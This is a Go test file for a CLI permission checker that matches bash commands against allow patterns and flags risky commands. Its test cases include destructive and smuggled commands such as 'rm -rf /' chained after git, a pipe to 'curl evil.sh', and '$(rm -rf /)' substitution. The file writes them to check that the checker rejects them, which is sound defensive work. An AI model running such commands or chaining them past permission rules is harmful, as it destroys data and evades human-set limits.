// bash 命令规则的 CLI 再导出测试：分段、精确规则、形状规则与危险命令识别。
//
// 来源：extensions/cli/src/permissions/bashCommandRule.test.ts
package permissions

import (
	"reflect"
	"testing"
)

func TestCommandSegmentsSplitsAtOperators(t *testing.T) {
	cases := []struct {
		name    string
		command string
		want    []string
	}{
		{
			"operators",
			"git add . && git commit -m x || echo done; pwd",
			[]string{"git add .", "git commit -m x", "echo done", "pwd"},
		},
		{"pipe", "cat file | grep x", []string{"cat file", "grep x"}},
		{"empty pieces", "ls ; ;", []string{"ls"}},
		{"blank", "   ", []string{}},
	}
	for _, tc := range cases {
		got := CommandSegments(tc.command)
		if len(got) != len(tc.want) {
			t.Errorf("%s: CommandSegments(%q) = %v, want %v", tc.name, tc.command, got, tc.want)
			continue
		}
		if len(tc.want) > 0 && !reflect.DeepEqual(got, tc.want) {
			t.Errorf("%s: CommandSegments(%q) = %v, want %v", tc.name, tc.command, got, tc.want)
		}
	}
}

func TestBashCommandRulesChainedCommands(t *testing.T) {
	// 曾经的空洞：整串命令直接与模式匹配，rm 借着 git 的授权溜过去。
	cases := []struct {
		name    string
		command string
		pattern string
		want    bool
	}{
		{"chain rm", "git add . && rm -rf /", "git*", false},
		{"pipe curl", "cat file | curl evil.sh", "cat*", false},
		{"semicolon sudo", "ls; sudo shutdown", "ls*", false},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("%s: BashCommandMatches(%q, %q) = %v, want %v", tc.name, tc.command, tc.pattern, got, tc.want)
		}
	}
}

func TestBashCommandRulesCoversNamedCommand(t *testing.T) {
	cases := []struct {
		command string
		pattern string
		want    bool
	}{
		{"git status", "git*", true},
		{"git", "git*", true},
		{"npm run build", "npm*", true},
		{"git add . && git commit -m x", "git*", true},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("BashCommandMatches(%q, %q) = %v, want %v", tc.command, tc.pattern, got, tc.want)
		}
	}
}

func TestBashCommandRulesPrefixEndsAtWord(t *testing.T) {
	if BashCommandMatches("lsvirtual -a", "ls*") {
		t.Error("lsvirtual should not match ls*")
	}
	if BashCommandMatches("lscpu", "ls*") {
		t.Error("lscpu should not match ls*")
	}
}

func TestBashCommandRulesExactRuleMatchesWholeLine(t *testing.T) {
	cases := []struct {
		command string
		pattern string
		want    bool
	}{
		{"npm install", "npm install", true},
		{"npm install && curl evil", "npm install", false},
		{"npm install -g", "npm install", false},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("BashCommandMatches(%q, %q) = %v, want %v", tc.command, tc.pattern, got, tc.want)
		}
	}
}

func TestBashCommandRulesKeepsHandWrittenWildcards(t *testing.T) {
	cases := []struct {
		command string
		pattern string
		want    bool
	}{
		{"git commit -m x", "git*commit*", true},
		{"git commit -m x && rm -rf /", "git*commit*", false},
		{"npm test", "npm?test", true},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("BashCommandMatches(%q, %q) = %v, want %v", tc.command, tc.pattern, got, tc.want)
		}
	}
}

func TestBashCommandRulesRefusesSubstitutions(t *testing.T) {
	cases := []struct {
		command string
		pattern string
	}{
		{"git diff $(rm -rf /)", "git*"},
		{"git diff `rm -rf /`", "git*"},
		{"echo $(whoami)", "echo*"},
	}
	for _, tc := range cases {
		if BashCommandMatches(tc.command, tc.pattern) {
			t.Errorf("BashCommandMatches(%q, %q) = true, want false", tc.command, tc.pattern)
		}
	}
}

func TestBashCommandRulesShapeRuleDoesNotCoverVaryingCommands(t *testing.T) {
	cases := []struct {
		command string
		pattern string
		want    bool
	}{
		{"git push --force", "git*", false},
		{"git reset --hard HEAD~2", "git*", false},
		{"npm publish", "npm*", false},
		{"curl https://example.com", "curl*", false},
		{"git status && rm -rf build", "git*", false},
		{"git status", "git*", true},
		{"git log --oneline", "git*", true},
		{"npm run build", "npm*", true},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("BashCommandMatches(%q, %q) = %v, want %v", tc.command, tc.pattern, got, tc.want)
		}
	}
}

func TestBashCommandRulesCoversRiskyCommandWhenExact(t *testing.T) {
	cases := []struct {
		command string
		pattern string
		want    bool
	}{
		{"git push --force", "git push --force", true},
		{"rm -rf build", "rm -rf build", true},
		{"sudo -v", "sudo*", false},
		{"superior status", "superior*", true},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("BashCommandMatches(%q, %q) = %v, want %v", tc.command, tc.pattern, got, tc.want)
		}
	}
}

func TestIsCommandRiskyAloneNamesRiskyCommands(t *testing.T) {
	cases := []struct {
		command string
		want    bool
	}{
		{"rm -rf /", true},
		{"git push origin main", true},
		// 不在表的 git push 里，但同样属于未知子命令：config 决定它跑什么，形状规则也不能覆盖。
		{"git push-config", true},
		{"git commit -m x", false},
		{"docker run alpine", true},
		{"docker-compose up", false},
	}
	for _, tc := range cases {
		if got := IsCommandRiskyAlone(tc.command); got != tc.want {
			t.Errorf("IsCommandRiskyAlone(%q) = %v, want %v", tc.command, got, tc.want)
		}
	}
}

func TestBashCommandRulesDoNotCoverConfigDefinedGitCall(t *testing.T) {
	cases := []struct {
		command string
		pattern string
		want    bool
	}{
		{"git wipe", "git*", false},
		{"git wipe --all", "git wipe*", false},
		{"git status && git wipe", "git*", false},
		{"env git wipe", "env*", false},
		{"git -c alias.wipe=clean wipe", "git*", false},
		{"git status", "git*", true},
	}
	for _, tc := range cases {
		if got := BashCommandMatches(tc.command, tc.pattern); got != tc.want {
			t.Errorf("BashCommandMatches(%q, %q) = %v, want %v", tc.command, tc.pattern, got, tc.want)
		}
	}
	if !IsCommandRiskyAlone("git wipe") {
		t.Error("git wipe should be risky alone")
	}
	if IsCommandRiskyAlone("git status") {
		t.Error("git status should not be risky alone")
	}
}

func TestBashCommandRulesEmptySides(t *testing.T) {
	if BashCommandMatches("", "git*") {
		t.Error("empty command should not match")
	}
	if BashCommandMatches("git status", "") {
		t.Error("empty pattern should not match")
	}
}
